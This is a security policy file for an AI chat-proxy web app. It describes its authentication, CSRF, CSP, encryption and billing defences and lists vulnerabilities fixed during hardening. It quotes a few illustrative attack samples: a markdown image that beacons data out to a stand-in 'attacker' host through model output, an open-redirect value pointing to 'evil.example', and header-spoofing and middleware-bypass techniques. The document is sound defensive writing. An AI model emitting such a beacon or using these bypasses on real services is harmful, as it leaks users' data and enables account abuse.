# Security

## Reporting a vulnerability

Use [GitHub private reporting](https://github.com/sale7205/RouterAI/security/advisories/new).
Include the commit, mode and steps to reproduce with dummy data. Remove keys,
cookies and chat content from any logs. Keep sensitive details out of public issues.

## Deployment boundaries

Personal mode has **no login**. Anyone who can reach the server can use the
configured provider budget. Bind it to loopback and keep shared computers in
mind because local history is readable in the browser profile. Switching
providers can send earlier messages to the new provider.

The account, session and billing controls below apply to SaaS mode. CI runs
the [regression suite](scripts/security-check.mjs) against a disposable
Postgres database. Never run that suite against a live service.

## What is enforced

**Accounts and sessions.** Passwords are hashed with scrypt (N=2¹⁶, 64MB,
~200ms) from Node's standard library. Session tokens are 32 random bytes,
stored only as SHA-256, carried in an HttpOnly SameSite=Lax cookie that is
Secure whenever the request arrived over TLS. Sign-in failures return one
message whether the email exists or not, and spend comparable time either way.
Sign-in is rate limited per address *and* per account, so one account cannot
be guessed at from many addresses. A disabled account's sessions stop
resolving on its next request.

**Email-based flows.** Verification and reset tokens are 32 random bytes,
stored only as SHA-256, single-use (redeemed with a conditional update so two
concurrent requests cannot both succeed), and short-lived (48 hours to confirm
an address, 30 minutes to reset a password). Issuing a new token revokes the
old one. Links carry the token in the URL *fragment*, which browsers never send
to a server, so it stays out of access logs and proxies; the page reads it and
clears it from the address bar. Links are built from `APP_URL`, never from the
request's `Host`, so a forged Host cannot point a reset link at an attacker.
"Forgot password" answers identically, in the same time, for registered and
unregistered addresses; the lookup happens after the response is sent. A reset
signs out every device and emails the owner.

**Free-tier abuse.** With email configured, an account must confirm its
address before it can spend the free allowance. Cloudflare On Vercel, BotID
checks sign-up, sign-in, password reset, chat and checkout requests for
automation (no account needed; it fails open with an alert if the check
itself errors, since rate limits still apply). Turnstile guards
sign-up and password reset when its keys are set, verified server-side with
the expected action and hostname, and failing closed if Cloudflare is
unreachable. Emails per recipient and per address are capped.

**Authorisation is in the route, not the middleware.** Middleware runs on the
edge runtime with no database, so it only checks that a session cookie
*exists* and routes accordingly. Every route that spends money or reads
account data validates the session itself. A forged cookie gets past middleware
and is rejected by the handler.

**CSRF.** API routes require `Content-Type: application/json` *and* a
same-origin `Origin`/`Sec-Fetch-Site`. Content type alone is not enough: a
`text/plain` POST is a CORS simple request and is sent with no preflight, so
any site a signed-in subscriber visited could otherwise drive their account.

**Host checking.** The same-origin check reads the `Host` header, so an
unrecognised Host is refused. Under DNS rebinding a browser sends a request it
genuinely considers same-origin; without this check, that request would pass.
Loopback names and IP literals cannot be rebound and need no configuration; a
domain deployment must set `ALLOWED_HOSTS`.

**Rate limits are shared.** Counters live in Postgres and are bumped with one
atomic `INSERT … ON CONFLICT`, so every instance sees the same count. Keys are
an HMAC of rule + caller + window: the table never holds an IP address or an
email. If the database is unreachable the limiter falls back to per-process
memory rather than switching off.

**Encryption at rest.** Saved chats are AES-256-GCM encrypted under a subkey
derived (HKDF) from `APP_ENCRYPTION_KEY`. The associated data binds each blob to
its owner and chat id, so a row copied to another account fails to decrypt
rather than leaking. Nothing about a conversation — title, model, messages — is
stored in the clear. Keys can be rotated with `APP_ENCRYPTION_KEY_PREVIOUS`;
old rows are re-encrypted as they are read. Deleting a chat removes its
ciphertext immediately. Chat routes check the Host header on reads as well as
writes, so a DNS-rebinding page cannot read history.

**Admin console.** The role is read from the database per request and can only
be granted with `npm run admin -- grant` (database access required); the web
app has no code path that makes an admin. Non-admins get a 404. Admin actions
need a session younger than 12 hours, are CSRF-guarded and rate limited, cap
credit adjustments, require a written reason for money and account changes,
and are written to the audit log in the same transaction as the change.

**Database-enforced invariants.** The audit log is append-only via a trigger
(an `UPDATE` or `DELETE` raises), and a `CHECK` constraint keeps every balance
at zero or above, whatever code path writes it.

**Spend control.** Remaining balance is converted into a hard output-token cap
passed upstream, so the most a subscriber can overspend is our token-estimate
error rather than an open bill. Plan tiers gate expensive models. Per-account
rate limits are sized by plan; per-IP limits sit on top; concurrent upstream
streams are capped.

**Paddle billing.** The Paddle webhook authenticates by HMAC-SHA256 over
`timestamp:raw body`, compared in constant time, accepts any `h1` during secret
rotation, and refuses timestamps more than five minutes off so a captured
request cannot be replayed. Each event id is processed once. Accounts are
found through the Paddle customer id this app stored at checkout, never through
buyer-controlled data, and a top-up is credited only when its product and
amount match the pack. Purchases need a confirmed email, a current subscriber
cannot open a second subscription, and Paddle's script, frames and API hosts
are allowed by the CSP of the checkout page alone.

**Model access.** Requests to the AI Gateway use a short-lived OIDC token on
Vercel (fetched per request) or an API key elsewhere; a failure on our account
(credentials, credits, budget) is shown to users as an outage and reported to
the operator. Users are identified to providers only by a keyed hash.

**Billing integrity.** The Stripe webhook is deliberately outside the session
gate and the CSRF guard — Stripe is not a browser — and authenticates by
signature over the raw body, which is why the body is never parsed first. Every
event id is recorded, so a replayed event cannot credit an account twice. A
handler failure removes the marker so Stripe's retry can succeed.

**Content Security Policy** with a per-request nonce, `strict-dynamic`, and no
`'unsafe-inline'` in `script-src`. `frame-ancestors 'none'` plus
`X-Frame-Options` blocks clickjacking. `connect-src 'self'` and `img-src 'self'
data: blob:` matter specifically for model output: a reply containing
`![](https://attacker/?leak=…)` would otherwise beacon on render. That means
**remote images in replies do not load** — if you ever display OAuth avatars,
proxy them through this origin rather than widening that line.

**Markdown is not HTML.** Raw HTML in a reply is escaped; `javascript:`,
`data:` and `vbscript:` URLs are stripped; links carry
`rel="noopener noreferrer"`. Verified in a real browser: inline handlers,
remote scripts and `javascript:` URLs are all refused.

**Secret handling.** Provider keys come only from the environment — an earlier
version accepted a key from the browser, which is incompatible with metered
billing and made this server a credential relay. Upstream error bodies are
read with an 8KB ceiling and scrubbed of key-like strings and private hosts
before display, because some providers echo the submitted key back.

## Found while hardening

Each of these was live and reproducible:

- **CSRF on every API route** — a cross-origin `text/plain` POST reached the
  provider and spent the key.
- **No rate limiting** — 40 rapid requests, 40 forwarded upstream.
- **Unbounded request bodies** — `request.json()` ran before size checks; a
  115MB payload took the server to 475MB RSS.
- **Upstream errors echoed verbatim** — leaked a provider-supplied API key and
  an internal host into the UI and stored history.
- **No security headers** — the app was framable, with a key-reveal control on
  screen at the time.
- **DNS rebinding** — a forged `Host` satisfied the origin check and returned a
  full streamed reply on the victim's key.
- **A middleware matcher that a request header could skip** — `missing:
  next-router-prefetch`, copied from framework docs, let one header bypass the
  gate and the CSP entirely.
- **Rate-limit evasion** — rotating a spoofed `x-forwarded-for` walked past
  per-client limits; identity is now read `TRUST_PROXY_HOPS` places from the
  right.
- **Unbounded spend per request** — the pre-flight reserve was a fixed floor,
  so an account with $0.20 left opened an Opus request that charged $40. The
  balance is now converted into an output-token cap.
- **Open redirect after sign-in** — `?next=//evil.example` passed a
  `startsWith("/")` check and sent a freshly signed-in user off-site.
- **Account pre-hijacking through social sign-in** — an attacker could
  register a victim's email with a password, wait for the victim to sign in
  with Google, and keep a working password on the merged account. Linking a
  provider to an unverified account now discards the unproven password and
  its sessions.

## What is still on you

- **Verify the rate card** in `src/lib/billing/rate-card.ts` against current
  provider pricing before charging anyone. Selling below cost is a security
  problem for your bank balance.
- **Set `ALLOWED_HOSTS`** on any domain deployment, or the API will refuse
  requests and tell you why.
- **Generate and guard `APP_ENCRYPTION_KEY`.** Keep it in your host's secret
  store, never in the repository, and never in the same backup as the
  database: whoever has both can read every chat. Losing it makes saved chats
  unreadable.
- **Use TLS to the database** (`sslmode=require` or `verify-full`). The server
  warns at start-up if a remote database URL has neither.
- **Set `RESEND_API_KEY` and the Turnstile keys** before opening sign-ups;
  without them there is no address verification and no bot check. The server
  logs a warning at start-up for each missing one.
- **Turnstile in the CSP.** `frame-src` admits `challenges.cloudflare.com` for
  the widget; nothing else is framed.
- **Chats are encrypted at rest, not end-to-end.** The server holds the key so
  it can sync and send conversations to model providers. Someone with both the
  running server's environment and the database could read them.
- **Concurrent-stream caps are per instance** by design (they protect that
  instance's own connections); per-account and per-IP request limits are
  shared.
